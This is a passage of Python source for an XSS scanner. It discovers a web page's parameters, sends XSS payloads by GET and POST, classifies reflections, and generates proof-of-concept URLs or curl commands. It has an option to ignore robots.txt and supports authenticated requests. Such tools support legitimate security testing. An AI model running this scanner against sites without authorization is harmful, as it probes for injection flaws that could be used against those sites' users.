                script_text, re.IGNORECASE
            )
            
            for pattern in fetch_patterns:
                if pattern.startswith('/') or pattern.startswith('http'):
                    # Try to determine method
                    is_post = bool(re.search(r'(?:\.post|POST|method\s*[:=]\s*["\']POST["\'])', script_text, re.IGNORECASE))
                    method = 'POST' if is_post else 'GET'
                    content_type = 'application/json' if is_post else 'text/html'
                    
                    # Get params from nearby code context (already filtered by extract_params_from_javascript)
                    endpoint_params = list(set(js_params))[:15]  # Limit to 15 params
                    
                    if endpoint_params:
                        endpoint = {
                            "path": pattern if pattern.startswith('/') else urllib.parse.urlparse(pattern).path,
                            "method": method,
                            "content_type": content_type,
                            "params": endpoint_params
                        }
                        fetch_endpoints.append(endpoint)
        
        # Add discovered fetch endpoints
        for endpoint in fetch_endpoints:
            # Simple duplicate check
            is_duplicate = False
            for existing in endpoints:
                if existing['path'] == endpoint['path'] and existing['method'] == endpoint['method']:
                    # Merge params
                    existing['params'] = list(set(existing['params'] + endpoint['params']))
                    is_duplicate = True
                    break
            if not is_duplicate:
                endpoints.append(endpoint)
                print(f"Discovered API endpoint from JS: {endpoint['method']} {endpoint['path']} with params: {endpoint['params']}")
        
        # 5) Add GET endpoint for discovered query parameters (if meaningful)
        if query_params_set:
            query_params_list = sorted(list(query_params_set))
            endpoint = {
                "path": base_url_parsed.path or '/',
                "method": "GET",
                "content_type": "text/html",
                "params": query_params_list
            }
            endpoints.append(endpoint)
            print(f"Discovered GET endpoint: {endpoint['path']} with query params: {query_params_list}")
        
        # 6) If we discovered params from JS but no endpoints, create one (only if meaningful)
        if js_params_all and not any(ep['params'] for ep in endpoints if js_params_all.intersection(ep['params'])):
            # Filter to only meaningful params (already filtered by extract_params_from_javascript)
            js_params_list = sorted(list(js_params_all))[:15]  # Limit to 15 params
            
            if js_params_list:
                # Add POST endpoint (likely JSON API)
                endpoint_post = {
                    "path": base_url_parsed.path or '/',
                    "method": "POST",
                    "content_type": "application/json",
                    "params": js_params_list
                }
                endpoints.append(endpoint_post)
                print(f"Discovered POST endpoint from JS: {endpoint_post['path']} with params: {js_params_list}")
        
        # 7) If still no endpoints found, use discovered params or common defaults
        if not endpoints:
            discovered_list = sorted(list(all_discovered_params))[:15] if all_discovered_params else []
            
            # If we have discovered params, use them
            if discovered_list:
                endpoint = {
                    "path": base_url_parsed.path or '/',
                    "method": "GET",
                    "content_type": "text/html",
                    "params": discovered_list
                }
                endpoints.append(endpoint)
                print(f"Discovered GET endpoint using found parameters: {endpoint['path']} with params: {discovered_list}")
            else:
                # Last resort: common parameter names based on URL path
                path_lower = base_url_parsed.path.lower()
                common_params = []
                
                # Try to infer from path
                if 'user' in path_lower:
                    common_params = ['username', 'email', 'id', 'name']
                elif 'task' in path_lower or 'todo' in path_lower:
                    common_params = ['task', 'title', 'description', 'id', 'status']
                elif 'search' in path_lower or 'query' in path_lower:
                    common_params = ['q', 'query', 'search', 'keyword']
                elif 'api' in path_lower:
                    common_params = ['id', 'name', 'data', 'value']
                else:
                    common_params = ['id', 'name', 'value', 'data', 'param']
                
                endpoint = {
                    "path": base_url_parsed.path or '/',
                    "method": "GET",
                    "content_type": "text/html",
                    "params": common_params
                }
                endpoints.append(endpoint)
                print(f"Using intelligent defaults based on URL path: {endpoint['path']} with params: {common_params}")
        
        return endpoints
        
    except Exception as e:
        print(f"Error discovering inputs: {str(e)}")
        import traceback
        traceback.print_exc()
        # Return at least a basic endpoint
        base_url_parsed = urllib.parse.urlparse(url)
        return [{
            "path": base_url_parsed.path or '/',
            "method": "GET",
            "content_type": "text/html",
            "params": ['id', 'name', 'value', 'data']
        }]


def inspect_html_for_payload(response_text: str, payload: str):
    """Inspect HTML content with BeautifulSoup and return context and evidence snippets.
    Returns tuple (context, evidence_snippet, found_details)
    context: 'raw_html', 'attribute', 'script_tag', 'text_node', None
    found_details: dict with details to help craft POC
    """
    soup = BeautifulSoup(response_text, 'html.parser')

    # 1) Check for script tag containing payload (raw)
    script_tags = soup.find_all('script')
    for s in script_tags:
        s_text = s.string or ''
        if payload in s_text:
            return 'script_tag', snippet_around(s_text, payload), {"tag": "script", "location": "inline_script"}

    # 2) Check attributes of tags
    for tag in soup.find_all(True):
        for attr, val in tag.attrs.items():
            val_str = ' '.join(val) if isinstance(val, list) else str(val)
            if payload in val_str:
                return 'attribute', snippet_around(val_str, payload), {"tag": tag.name, "attr": attr, "value_preview": val_str[:200]}

    # 3) Check text nodes
    body_text = soup.get_text()
    if payload in body_text:
        return 'text_node', snippet_around(body_text, payload), {"tag": "text"}

    return None, None, None

def snippet_around(text, needle, width=150):
    """Extract a readable snippet around the payload, cleaning up whitespace."""
    idx = text.find(needle)
    if idx == -1:
        return text[:width].strip()
    start = max(0, idx - width//2)
    end = min(len(text), idx + len(needle) + width//2)
    snippet = text[start:end].strip()
    # Replace multiple spaces/newlines with single space for readability
    snippet = ' '.join(snippet.split())
    return snippet

def format_evidence(context, evidence_snippet, details, payload, result_type):
    """
    Format evidence in a clear, understandable way.
    Returns a structured evidence object.
    """
    evidence_obj = {
        "description": "",
        "context": context,
        "snippet": evidence_snippet,
        "details": details
    }
    
    if result_type == "CONFIRMED":
        if context == "script_tag":
            evidence_obj["description"] = f"Payload found in <script> tag - XSS CONFIRMED! The payload '{payload}' appears directly in JavaScript code, which means it can execute."
            evidence_obj["location"] = "JavaScript code (script tag)"
            evidence_obj["exploitability"] = "High - Direct execution in script context"
        elif context == "attribute":
            evidence_obj["description"] = f"Payload found in HTML attribute. Found in {details.get('tag', 'tag')} element's {details.get('attr', 'attribute')} attribute."
            evidence_obj["location"] = f"HTML attribute ({details.get('attr', 'attribute')})"
            evidence_obj["exploitability"] = "Medium - May need context-breaking payload"
        else:
            evidence_obj["description"] = f"Payload '{payload}' found raw in HTML response."
            evidence_obj["location"] = "HTML content"
            evidence_obj["exploitability"] = "To be determined"
    
    elif result_type == "POTENTIAL":
        evidence_obj["description"] = f"Payload reflection detected. Payload '{payload}' appears in response, but context needs verification."
        evidence_obj["location"] = details.get('location', 'HTML response')
        evidence_obj["exploitability"] = "Potential - Manual verification recommended"
    
    elif result_type == "ESCAPED":
        evidence_obj["description"] = f"Payload found but escaped (HTML encoded). Payload '{payload}' was reflected but safely escaped (e.g., &lt; instead of <)."
        evidence_obj["location"] = "HTML content (escaped)"
        evidence_obj["exploitability"] = "Low - Properly escaped, not directly exploitable"
    
    return evidence_obj

def is_html_content_type(ct: str):
    return ct and 'text/html' in ct.lower()

def is_json_content_type(ct: str):
    if not ct:
        return False
    return 'application/json' in ct.lower() or ct.strip().startswith('{') or ct.strip().startswith('[')

def check_server_validation(response, param_name):
    """If server rejects input (400+) look into JSON for validation messages referencing param_name."""
    try:
        j = response.json()
    except Exception:
        return None
    if isinstance(j, dict):
        # stringify values and search for keywords
        combined = ' '.join([json.dumps(v) if not isinstance(v, str) else v for v in j.values()])
        if param_name in combined or 'invalid' in combined.lower() or 'error' in combined.lower():
            return {"type": "validation", "snippet": combined[:800]}
    return None

def analyze_response(idx, method, url, param, payload, response, headers_sent, body_sent):
    result = {
        "endpoint": f"{method} {url}",
        "param": param,
        "payload": payload,
        "result": None,
        "confidence": None,
        "evidence": None,
        "poc": None
    }

    status = response.status_code
    ct = response.headers.get('Content-Type', '')

    # Logging disabled - no log_request call

    # 1) Server-side rejection / validation
    if status >= 400:
        v = check_server_validation(response, param)
        if v:
            result.update({"result": "REJECTED", "confidence": "high", "evidence": v["snippet"], "poc": None})
            return result
        # Rate limit handling
        if status == 429 or 'rate' in response.text.lower():
            result.update({"result": "REJECTED", "confidence": "high", "evidence": f'HTTP {status} rate-limited', "poc": None})
            return result
        # Generic rejection -> don't mark as vulnerable
        result.update({"result": "REJECTED", "confidence": "high", "evidence": f"HTTP {status}", "poc": None})
        return result

    text = response.text or ''
    # 2) If JSON content-type and payload appears -> don't CONFIRM, mark as POTENTIAL or ESCAPED
    if is_json_content_type(ct) or (text.strip().startswith('{') or text.strip().startswith('[')):
        if payload in text or html_lib.escape(payload) in text or urllib.parse.unquote(payload) in text:
            # it's reflected in JSON; not directly exploitable unless frontend uses it unsafely
            evidence_snippet = snippet_around(text, payload) if payload in text else snippet_around(text, html_lib.escape(payload))
            evidence_obj = format_evidence('json_response', evidence_snippet, {"location": "JSON response", "note": "Payload reflected in JSON - check if frontend uses it unsafely"}, payload, "POTENTIAL")
            # caller can decide to fetch UI and find sinks; here mark POTENTIAL
            result.update({"result": "POTENTIAL", "confidence": "medium", "evidence": evidence_obj, "poc": None})
            return result

    # 3) Check raw vs escaped in HTML responses
    if is_html_content_type(ct) or '<html' in text.lower():
        # raw presence
        raw_present = payload in text
        escaped_present = html_lib.escape(payload) in text
        url_decoded_present = urllib.parse.unquote(payload) in text or urllib.parse.unquote_plus(payload) in text

        # If escaped only -> ESCAPED
        if not raw_present and escaped_present:
            result.update({"result": "ESCAPED", "confidence": "high", "evidence": snippet_around(text, html_lib.escape(payload)), "poc": None})
            return result

        # If raw present, inspect context with BeautifulSoup
        if raw_present:
            ctx, evidence, details = inspect_html_for_payload(text, payload)
            if ctx == 'script_tag':
                # Very strong indicator
                # Create POC URL if GET, or curl if POST
                if method.upper() == 'GET':
                    poc = make_poc_get(url)
                else:
                    poc = make_poc_post_curl(url, headers_sent, body_sent if isinstance(body_sent, dict) else body_sent)
                result.update({"result": "CONFIRMED", "confidence": "high", "evidence": evidence, "poc": poc})
                return result
            elif ctx == 'attribute':
                # attribute injection needs breaking payload -> POTENTIAL/CONTEXT-NEEDS-BREAK
                suggestion = f"Context: attribute {details.get('attr')} in <{details.get('tag')}>. Try breaking context with a quote and event handler payload."
                result.update({"result": "POTENTIAL", "confidence": "medium", "evidence": evidence, "poc": suggestion})
                return result
            elif ctx == 'text_node':
                # Appears in text node raw; usually not exploitable
                result.update({"result": "ESCAPED", "confidence": "low", "evidence": evidence, "poc": None})
                return result

        # If only url-decoded present -> treat as POTENTIAL
        if url_decoded_present:
            result.update({"result": "POTENTIAL", "confidence": "low", "evidence": snippet_around(text, urllib.parse.unquote(payload)), "poc": None})
            return result

    # Default - no reflection detected
    result.update({"result": "REJECTED", "confidence": "high", "evidence": "no reflection detected", "poc": None})
    return result

def prepare_request_and_send(idx, base_url, ep, param, payload, session, verify_ssl=True, custom_headers: Optional[Dict[str, str]] = None):
    method = ep.get('method','GET').upper()
    path = ep.get('path','/')
    url = urllib.parse.urljoin(base_url, path)
    headers = {"User-Agent":"xss-scanner-fixed/1.0", "Accept":"*/*"}
    
    # Merge custom headers if provided
    if custom_headers:
        headers.update(custom_headers)
    
    body_sent = None

    if method == 'GET':
        # attach as query param (existing params preserved minimally)
        q = {param: payload}
        url_parts = list(urllib.parse.urlparse(url))
        qs = dict(urllib.parse.parse_qsl(url_parts[4], keep_blank_values=True))
        qs.update(q)
        url_parts[4] = urllib.parse.urlencode(qs, doseq=True)
        full_url = urllib.parse.urlunparse(url_parts)
        resp = session.get(full_url, headers=headers, timeout=TIMEOUT, verify=verify_ssl)
        return full_url, headers, None, resp
    else:
        # POST - determine content-type
        ct = ep.get('content_type','application/json').lower()
        if 'application/json' in ct:
            # For POST JSON, send full payload dict with param set
            payload_dict = {p: 'test' for p in ep.get('params', [])}
            payload_dict[param] = payload
            body_sent = payload_dict
            resp = session.post(url, json=payload_dict, headers={**headers, "Content-Type":"application/json"}, timeout=TIMEOUT, verify=verify_ssl)
            return url, {**headers, "Content-Type":"application/json"}, payload_dict, resp
        else:
            # form data
            form = {p: 'test' for p in ep.get('params', [])}
            form[param] = payload
            body_sent = form
            resp = session.post(url, data=form, headers={**headers, "Content-Type":"application/x-www-form-urlencoded"}, timeout=TIMEOUT, verify=verify_ssl)
            return url, {**headers, "Content-Type":"application/x-www-form-urlencoded"}, form, resp

def scan(base_url: str, endpoints: List[Dict], payloads: List[str], delay: float=DEFAULT_DELAY, mode: str='quick', verify_ssl=True, test_both_methods: bool = True, cookies: Optional[Dict[str, str]] = None, headers: Optional[Dict[str, str]] = None):
    """
    Scan endpoints with XSS payloads.
    If test_both_methods=True, test each endpoint with both GET and POST methods.
    """
    results = []
    ensure_dirs()
    session = requests.Session()
    
    # Add cookies to session if provided
    if cookies:
        for name, value in cookies.items():
            session.cookies.set(name, value)
    
    # Store headers for use in requests
    custom_headers = headers if headers else {}

    idx = 0
    for ep in endpoints:
        params = ep.get('params', [])
        original_method = ep.get('method', 'GET').upper()
        
        # Determine which methods to test
        methods_to_test = []
        if test_both_methods:
            # Test both GET and POST for each endpoint
            methods_to_test = ['GET', 'POST']
        else:
            # Use original method only
            methods_to_test = [original_method]
        
        for test_method in methods_to_test:
            # Create a copy of endpoint with modified method for testing
            test_ep = ep.copy()
            test_ep['method'] = test_method
            
            # For POST, determine content type - try both JSON and form data
            if test_method == 'POST':
                # Try JSON first, then form data
                content_types = ['application/json', 'application/x-www-form-urlencoded']
            else:
                # For GET, only one content type
                content_types = ['text/html']
            
            for content_type in content_types:
                test_ep['content_type'] = content_type
                
                for param in params:
                    # Always test all payloads regardless of mode
                    to_test = payloads
                    
                    for payload in to_test:
                        idx += 1
                        full_url, headers_sent, body_sent, resp = None, None, None, None
                        try:
                            full_url, headers_sent, body_sent, resp = prepare_request_and_send(
                                idx, base_url, test_ep, param, payload, session, verify_ssl=verify_ssl, custom_headers=custom_headers
                            )
                        except Exception as e:
                            # Don't add rejected results to output, just continue
                            time.sleep(delay)
                            continue

                        analysis = analyze_response(idx, test_method, full_url, param, payload, resp, headers_sent, body_sent)
                        results.append(analysis)

                        # If rate limit, stop scanning further
                        if resp is not None and resp.status_code == 429:
                            print("Rate limited (429) - stopping scan")
                            save_results(results)
                            return results

                        time.sleep(delay)

    save_results(results)
    return results

def main():
    parser = argparse.ArgumentParser(description='XSS scanner with automatic input discovery using headless browser')
    parser.add_argument('--url', '-u', help='URL of the page to scan (automatic input discovery)')
    parser.add_argument('--input', '-i', help='JSON file with base_url and endpoints definition (legacy mode)')
    parser.add_argument('--mode', choices=['quick','full'], default='quick', help='quick: test first payload per param; full: test all payloads')
    parser.add_argument('--delay', type=float, default=DEFAULT_DELAY, help='delay between requests in seconds')
    parser.add_argument('--no-ssl-verify', action='store_true', help='do not verify SSL certificates')
    parser.add_argument('--payloads-file', help='optional file containing payloads (one per line)')
    parser.add_argument('--use-browser', action='store_true', default=True, help='Use Playwright headless browser for JS execution and real field extraction (default: True)')
    parser.add_argument('--no-browser', dest='use_browser', action='store_false', help='Disable browser and use static HTML parsing instead')
    parser.add_argument('--force', action='store_true', help='Ignore robots.txt (use with caution)')
    parser.add_argument('--test-both-methods', action='store_true', default=True, help='Test both GET and POST methods for each endpoint (default: True)')
    parser.add_argument('--test-original-method-only', dest='test_both_methods', action='store_false', help='Test only the original method specified in endpoint')
    parser.add_argument('--cookie', help='Cookie string to use in requests (e.g., "token=abc123; session=xyz")')
    parser.add_argument('--header', action='append', help='HTTP header to add to requests (e.g., "Authorization: Bearer TOKEN"). Can be used multiple times.')
    args = parser.parse_args()

    # Determine if using URL mode or input file mode
    if args.url:
        # Automatic discovery mode
        base_url_parsed = urllib.parse.urlparse(args.url)
        base_url = f"{base_url_parsed.scheme}://{base_url_parsed.netloc}"
        
        print(f"Discovering inputs from: {args.url}")
        verify_ssl = not args.no_ssl_verify
        session = requests.Session()
        
        # Parse cookies if provided
        cookies = None
        if args.cookie:
            cookies = parse_cookie_string(args.cookie)
            print(f"Using cookies: {', '.join(cookies.keys())}")
        
        # Parse headers if provided
        headers = None
        if args.header:
            headers = {}
            for header_str in args.header:
                parsed = parse_header_string(header_str)
                headers.update(parsed)
            if headers:
                print(f"Using headers: {', '.join(headers.keys())}")
        
        # Check if browser should be used
        use_browser = args.use_browser
        if use_browser and not PLAYWRIGHT_AVAILABLE:
            print("Warning: Playwright not available. Falling back to static HTML parsing.")
            print("Install with: pip install playwright && playwright install chromium")
            use_browser = False
        
        endpoints = discover_inputs_from_page(args.url, session, verify_ssl=verify_ssl, use_browser=use_browser, cookies=cookies, headers=headers)
        
        if not endpoints:
            print("No inputs discovered. Exiting.")
            return
        
        print(f"\nDiscovered {len(endpoints)} endpoint(s) with inputs to test.")
        
    elif args.input:
        # Legacy mode: read from JSON file
        if not os.path.isfile(args.input):
            print('Input JSON file not found. Create a JSON file as described in the README.')
            return

        with open(args.input, 'r', encoding='utf-8') as f:
            cfg = json.load(f)

        base_url = cfg.get('base_url').strip()
        endpoints = cfg.get('endpoints', [])
        
        if not endpoints:
            print("No endpoints found in JSON file.")
            return
            
    else:
        parser.print_help()
        print("\nError: Either --url or --input must be provided.")
        return

    # load payloads
    if args.payloads_file and os.path.isfile(args.payloads_file):
        with open(args.payloads_file, 'r', encoding='utf-8') as pf:
            payloads = [line.strip() for line in pf if line.strip()]
    else:
        payloads = DEFAULT_PAYLOADS

    verify_ssl = not args.no_ssl_verify

    # Parse cookies if provided
    cookies = None
    if args.cookie:
        cookies = parse_cookie_string(args.cookie)
    
    # Parse headers if provided
    headers = None
    if args.header:
        headers = {}
        for header_str in args.header:
            parsed = parse_header_string(header_str)
            headers.update(parsed)
    
    print(f"\nStarting scan on {len(endpoints)} endpoint(s)...")
    print(f"Payload count: {len(payloads)} payloads")
    print(f"Test both methods (GET+POST): {args.test_both_methods}")
    if cookies:
        print(f"Using cookies: {', '.join(cookies.keys())}")
    if headers:
        print(f"Using headers: {', '.join(headers.keys())}")
    print("Testing ALL payloads on ALL discovered inputs...")
    results = scan(base_url, endpoints, payloads, delay=args.delay, mode=args.mode, verify_ssl=verify_ssl, test_both_methods=args.test_both_methods, cookies=cookies, headers=headers)

    # Collect all tested inputs/parameters
    all_tested_params = {}
    for ep in endpoints:
        endpoint_key = f"{ep['method']} {ep['path']}"
        all_tested_params[endpoint_key] = ep.get('params', [])

    # Filter to show only successful results (CONFIRMED, POTENTIAL, ESCAPED)
    successful_results = [r for r in results if r.get('result') in ['CONFIRMED', 'POTENTIAL', 'ESCAPED']]
    rejected_results = [r for r in results if r.get('result') == 'REJECTED']
    
    # Get scan number and save successful findings to detailed logs if any exist
    if successful_results:
        scan_number = get_next_scan_number()
        save_successful_logs(results, scan_number)
    
    # Print short human summary (only successful results)
    confirmed = [r for r in successful_results if r.get('result') == 'CONFIRMED']
    potential = [r for r in successful_results if r.get('result') == 'POTENTIAL']
    escaped = [r for r in successful_results if r.get('result') == 'ESCAPED']
    
    print('\n' + '='*70)
    print('Scan complete. Summary:')
    print('='*70)
    print(f'Confirmed: {len(confirmed)} | Potential: {len(potential)} | Escaped: {len(escaped)} | Rejected: {len(rejected_results)}')
    print(f'Total successful findings: {len(successful_results)}')
    print(f'Total tests performed: {len(results)}')
    
    # Print all tested inputs/parameters
    print('\n' + '-'*70)
    print('Tested Inputs/Parameters:')
    print('-'*70)
    for endpoint_key, params in all_tested_params.items():
        if params:
            print(f"\n{endpoint_key}:")
            print(f"  Parameters: {', '.join(params)}")
    print('-'*70)
    
    if confirmed:
        print('\n✅ Confirmed findings (POC snippets):')
        print('-'*70)
        for c in confirmed:
            poc_preview = c.get('poc', '')[:100] if c.get('poc') else 'N/A'
            print(f"\nEndpoint: {c['endpoint']}")
            print(f"Parameter: {c['param']}")
            print(f"POC: {poc_preview}")
            print(f"Evidence: {c.get('evidence', '')[:150]}")
        print('-'*70)
    
    if potential:
        print(f'\n⚠️  Potential findings: {len(potential)} (review manually)')
        # Show unique potential params
        potential_params = set()
        for p in potential:
            potential_params.add(f"{p['endpoint']} -> {p['param']}")
        if potential_params:
            print("Parameters with potential issues:")
            for pp in sorted(potential_params)[:10]:  # Show first 10
                print(f"  - {pp}")
            if len(potential_params) > 10:
                print(f"  ... and {len(potential_params) - 10} more")
    
    print('\n' + '='*70)


if __name__ == '__main__':
    main()
